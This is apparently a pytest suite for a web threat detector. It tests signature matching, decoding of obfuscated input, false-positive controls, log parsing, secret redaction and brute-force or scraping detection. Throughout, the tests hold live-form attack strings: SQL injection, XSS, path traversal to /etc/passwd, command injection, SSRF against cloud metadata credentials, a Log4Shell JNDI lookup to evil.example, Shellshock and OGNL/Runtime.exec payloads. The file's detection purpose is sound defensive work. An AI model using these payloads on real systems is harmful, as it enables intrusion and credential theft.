"""Detection-logic tests: normalisation, signatures, hard negatives, behaviour engine, redaction."""
from __future__ import annotations

import pytest

from src.web import behavior as bh
from src.web.behavior import BehaviorEngine
from src.web.detector import WebThreatDetector
from src.web.http_event import from_dict, parse_log_line, redact_for_storage
from src.web.normalize import normalize
from src.web.signatures import combine_weights, dominant_category, scan_event


def ev(url="/", method="GET", headers=None, body="", **kw):
    return from_dict({"method": method, "url": url, "headers": headers or {}, "body": body, **kw})


def score(e):
    h = scan_event(e)
    return combine_weights(h), dominant_category(h)


# ----------------------------------------------------------- normalisation ---
def test_normalize_defeats_multi_layer_encoding():
    n = normalize("%2527%2520OR%25201%253D1")
    assert n.text == "' or 1=1" and "multi_encoded" in n.flags


def test_normalize_handles_percent_u_entities_and_comments():
    assert "<script>" in normalize("%u003cscript%u003e").text
    assert "<script>" in normalize("&lt;script&gt;").text
    n = normalize("UN/**/ION/**/SELECT")
    assert "comment_obfuscation" in n.flags


# ------------------------------------------------------------- signatures ---
@pytest.mark.parametrize("url,cat", [
    ("/p?id=1' UNION SELECT username,password FROM users--", "SQL Injection"),
    ("/p?id=1%27%20or%20%271%27%3D%271", "SQL Injection"),
    ("/p?id=1;DROP%20TABLE%20users", "SQL Injection"),
    ("/p?id=1%20AND%20SLEEP(5)", "SQL Injection"),
    ("/s?q=%3Cscript%3Ealert(1)%3C/script%3E", "Cross-Site Scripting"),
    ("/s?q=%3Cimg%20src=x%20onerror=alert(1)%3E", "Cross-Site Scripting"),
    ("/s?q=%253Cscript%253Ealert(1)%253C%252Fscript%253E", "Cross-Site Scripting"),
    ("/dl?f=../../../../etc/passwd", "Path Traversal"),
    ("/dl?f=..%252f..%252f..%252fetc%252fpasswd", "Path Traversal"),
    ("/dl?f=php://filter/convert.base64-encode/resource=index", "Path Traversal"),
    ("/ping?h=8.8.8.8;cat%20/etc/passwd", "Command Injection"),
    ("/ping?h=8.8.8.8%7Cwhoami", "Command Injection"),
    ("/x?u=http://169.254.169.254/latest/meta-data/", "SSRF"),
    ("/x?t={{7*7}}", "Template Injection"),
])
def test_known_attacks_flagged_with_category(url, cat):
    s, c = score(ev(url))
    assert s >= 0.5, (url, s)
    assert c == cat


def test_header_attacks():
    assert score(ev("/", headers={"user-agent": "${jndi:ldap://evil.example/a}"}))[1] == "Log4Shell / JNDI"
    assert score(ev("/", headers={"user-agent": "() { :; }; /bin/cat /etc/passwd"}))[0] >= 0.9
    assert score(ev("/", headers={"user-agent": "sqlmap/1.7.2#stable"}))[1] == "Recon / Scanner"


def test_sensitive_file_and_scanner_paths():
    assert score(ev("/.git/config"))[0] >= 0.6
    assert score(ev("/wp-config.php.bak"))[0] >= 0.6
    assert score(ev("/phpmyadmin/index.php"))[0] >= 0.5


def test_json_and_nosql_bodies_are_inspected():
    e = ev("/api/login", "POST", {"content-type": "application/json"}, '{"user": {"$ne": null}, "pw": {"$ne": null}}')
    assert score(e)[0] >= 0.5
    e = ev("/api/items", "POST", {"content-type": "application/json"}, '{"title": "<script>alert(1)</script>"}')
    assert score(e)[1] == "Cross-Site Scripting"


@pytest.mark.parametrize("e", [
    ev("/"), ev("/products/42?color=red&size=XL&sort=price"), ev("/api/v2/orders/918273"),
    ev("/search?q=union+station+schedule"), ev("/search?q=how+to+select+a+laptop+from+the+list"),
    ev("/blog/drop-shipping-guide-2024"), ev("/search?q=C%2B%2B+tutorial&page=2"),
    ev("/contact", "POST", {"content-type": "application/x-www-form-urlencoded"}, "name=Patrick+O%27Brien&message=Hello+%26+thanks"),
    ev("/login", "POST", {"content-type": "application/x-www-form-urlencoded"}, "username=anne-marie&password=h4elC%24iFs%7Ex%27%22%3C"),
    ev("/api/v1/comments", "POST", {"content-type": "application/json"}, '{"note": "Tom & Jerry said: it\'s 5\' 11\\" and <3"}'),
    ev("/static/js/app.3f9a1b.js?v=12"), ev("/.well-known/security.txt"),
])
def test_benign_requests_not_flagged(e):
    s, _ = score(e)
    assert s < 0.5, (e.url, e.body, s, [h.rule_id for h in scan_event(e)])


def test_random_password_cannot_trigger_weak_rules():
    e = ev("/login", "POST", {"content-type": "application/x-www-form-urlencoded"}, "password=a%24ifs%7Ex%7C%7By%7D%25%5E%26")
    assert score(e)[0] < 0.5


def test_sqli_in_password_field_is_still_caught():
    e = ev("/login", "POST", {"content-type": "application/x-www-form-urlencoded"}, "username=a&password=%27+OR+1%3D1--+")
    assert score(e)[0] >= 0.5


# ----------------------------------------------------------- detector fusion ---
def test_detector_rules_only_gives_severity_and_explanation():
    det = WebThreatDetector(profile="balanced")
    v = det.analyze_one(ev("/p?id=1' UNION SELECT user,pass FROM users--"))
    assert v.severity in ("CRITICAL", "HIGH") and v.category == "SQL Injection" and v.is_threat
    assert v.hits and v.hits[0]["rule_id"].startswith("SQLI") and v.owasp.startswith("A03")
    clean = det.analyze_one(ev("/products?id=5"))
    assert clean.severity == "INFO" and not clean.is_threat


def test_profiles_change_thresholds_not_signature_hits():
    from pathlib import Path
    weak = ev("/x?q=select+name+from+products")        # a single weak rule (SQLI-009)
    bal = WebThreatDetector(profile="balanced").analyze_one(weak)
    sens = WebThreatDetector(profile="sensitive").analyze_one(weak)
    assert sens.sig_score == bal.sig_score             # same signature evidence
    assert sens.hits == bal.hits
    assert sens.ml_prob == bal.ml_prob                 # same raw ML probability
    assert sens.risk >= bal.risk                       # lower sensitive threshold never reduces risk
    assert not bal.is_threat or sens.is_threat         # sensitive is never quieter than balanced
    # In rules-only mode (no ML bundle), fused risk is strictly identical across profiles
    no_bundle = Path("__missing_bundle__.joblib")
    bal_r = WebThreatDetector(bundle_path=no_bundle, profile="balanced").analyze_one(weak)
    sens_r = WebThreatDetector(bundle_path=no_bundle, profile="sensitive").analyze_one(weak)
    assert sens_r.risk == bal_r.risk


# ------------------------------------------------------------ log parsing ---
def test_parse_combined_log_line(monkeypatch):
    from dataclasses import replace
    from src.web import http_event
    line = '203.0.113.9 - - [12/Dec/2026:10:00:01 +0000] "GET /search?q=%27+OR+1%3D1-- HTTP/1.1" 200 512 "-" "sqlmap/1.7" "198.51.100.4"'
    # Without TRUSTED_PROXIES, spoofable X-Forwarded-For MUST be ignored (keep peer IP)
    e_untrusted = parse_log_line(line)
    assert e_untrusted.method == "GET" and e_untrusted.status == 200 and e_untrusted.client_ip == "203.0.113.9"
    # With TRUSTED_PROXIES trusting the proxy peer, the forwarded client IP IS resolved
    monkeypatch.setattr(http_event, "settings", replace(http_event.settings, trusted_proxies="203.0.113.9/32"))
    e = parse_log_line(line)
    assert e.method == "GET" and e.status == 200 and e.client_ip == "198.51.100.4"
    assert e.user_agent.startswith("sqlmap") and e.ts and e.query.startswith("q=")
    assert score(e)[0] >= 0.5


def test_parse_json_log_line_and_garbage():
    e = parse_log_line('{"remote_addr":"198.51.100.5","request_method":"POST","request_uri":"/login","status":401,"http_user_agent":"curl/8"}')
    assert e.client_ip == "198.51.100.5" and e.status == 401 and e.method == "POST"
    assert parse_log_line("not a log line") is None and parse_log_line("") is None


# --------------------------------------------------------------- privacy ---
def test_redaction_masks_secrets_but_keeps_attack_evidence():
    e = ev("/login?token=abc123", "POST", {"authorization": "Bearer s3cr3t", "cookie": "sid=xyz", "content-type": "application/x-www-form-urlencoded"},
           "username=bob&password=hunter2&card=4111111111111111")
    r = redact_for_storage(e)
    assert r["headers"]["authorization"] == "[redacted]" and r["headers"]["cookie"] == "[redacted]"
    flat = dict(r["body_params"] + r["query_params"])
    assert flat["password"] == "[redacted]" and flat["card"] == "[redacted]" and flat["token"] == "[redacted]" and flat["username"] == "bob"
    kept = redact_for_storage(e, keep_names={"password"})
    assert dict(kept["body_params"])["password"] == "hunter2"


# -------------------------------------------------------------- behaviour ---
def test_brute_force_flood_and_repeat_offender(monkeypatch):
    eng = BehaviorEngine()
    found = []
    for i in range(12):
        found += eng.observe("1", "198.51.100.9", "POST", "/wp-login.php", 401, False, 1000 + i)
    assert any(f.category == "Brute Force" for f in found)
    # cooldown: no duplicate alert immediately after
    assert not any(f.category == "Brute Force" for f in eng.observe("1", "198.51.100.9", "POST", "/wp-login.php", 401, False, 1013))

    eng = BehaviorEngine()
    found = []
    for i in range(bh.settings.flood_per_min + 5):
        found += eng.observe("1", "203.0.113.7", "GET", "/", 200, False, 2000 + i * 0.01)
    assert any(f.category == "Request Flood" for f in found)

    eng = BehaviorEngine()
    found = []
    for i in range(6):
        found += eng.observe("1", "203.0.113.8", "GET", f"/a{i}", 200, True, 3000 + i)
    assert any(f.category == "Repeat Offender" for f in found)


def test_scanner_behaviour_by_404s():
    eng = BehaviorEngine()
    found = []
    for i in range(30):
        found += eng.observe("1", "203.0.113.20", "GET", f"/admin{i}", 404, False, 4000 + i)
    assert any(f.category == "Recon / Scanner" for f in found)


# ------------------------------------------------------------ round-1 extensions ---
from src.web.behavior import BehaviorEngine
from src.web.http_event import from_dict as _fd
from src.web.signatures import combine_weights as _cw, dominant_category as _dc, scan_event as _se


def _cat(url, **kw):
    ev = _fd({"method": kw.pop("method", "GET"), "url": url, "host": kw.pop("host", "xyz.com"), **kw})
    hits = _se(ev)
    return _dc(hits), _cw(hits), {h.rule_id for h in hits}


@pytest.mark.parametrize("url,rule", [
    ("/fetch?u=http://2130706433/admin", "SSRF-002"),
    ("/fetch?u=http://0x7f000001/", "SSRF-002"),
    ("/proxy?target=http://169.254.169.254/latest/meta-data/iam/security-credentials/", "SSRF-003"),
    ("/img?src=http://abc.oastify.com/x", "SSRF-004"),
    ("/a?x=%25%7B(%23_memberAccess%3D%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS)%7D", "CVE-001"),
    ("/template/aui/text-inline.vm?label=x", "CVE-003"),
    ("/x?a=${script:javascript:java.lang.Runtime.getRuntime().exec('id')}", "CVE-008"),
    ("/api?data[__proto__][isAdmin]=true", "PROTO-POLL-001"),
])
def test_new_signature_rules_fire(url, rule):
    cat, score, rules = _cat(url)
    assert rule in rules and score >= 0.5


def test_open_redirect_only_flags_external_targets():
    assert "REDIR-001" in _cat("/login?next=https://evil.example/phish")[2]
    assert "REDIR-001" in _cat("/login?next=//evil.example")[2]
    assert "REDIR-001" not in _cat("/login?next=/dashboard")[2]
    assert "REDIR-001" not in _cat("/login?next=https://xyz.com/home")[2]
    assert "REDIR-001" not in _cat("/login?next=https://app.xyz.com/home")[2]


def test_nextjs_middleware_bypass_header():
    assert "CVE-010" in _cat("/admin", headers={"x-middleware-subrequest": "middleware:middleware"})[2]


def test_honeypot_path_is_critical():
    cat, score, rules = _cat("/admin-backup/")
    assert "HONEY-001" in rules and cat == "Honeypot Trigger" and score > 0.9
    assert "HONEY-001" not in _cat("/about")[2]


def test_credential_stuffing_vs_single_account_bruteforce():
    b = BehaviorEngine(); t = 1000.0
    out = []
    for i in range(10):
        out += b.observe("1", "9.9.9.9", "POST", "/login", 401, False, t + i, user=f"user{i}@mail.com")
    assert any(f.category == "Credential Stuffing" for f in out)
    b2 = BehaviorEngine(); out2 = []
    for i in range(10):
        out2 += b2.observe("1", "8.8.8.8", "POST", "/login", 401, False, t + i, user="alice")
    assert not any(f.category == "Credential Stuffing" for f in out2)


def test_api_enumeration_and_scraper_detection():
    b = BehaviorEngine(); t = 2000.0; out = []
    for i in range(30):
        out += b.observe("1", "7.7.7.7", "GET", f"/api/users/{i}", 200, False, t + i * 0.5, id_key=("/api/users/{id}", str(i)))
    assert any(f.category == "API Abuse" for f in out)
    b = BehaviorEngine(); out = []
    for i in range(45):
        out += b.observe("1", "6.6.6.6", "GET", f"/products/p{i}", 200, False, t + i * 0.5, bot=True)
    assert any(f.category == "Scraper / Bot" for f in out)
    b = BehaviorEngine(); out = []
    for i in range(45):
        out += b.observe("1", "5.5.5.5", "GET", f"/products/p{i}", 200, False, t + i * 0.5, bot=False)
    assert not any(f.category == "Scraper / Bot" for f in out)
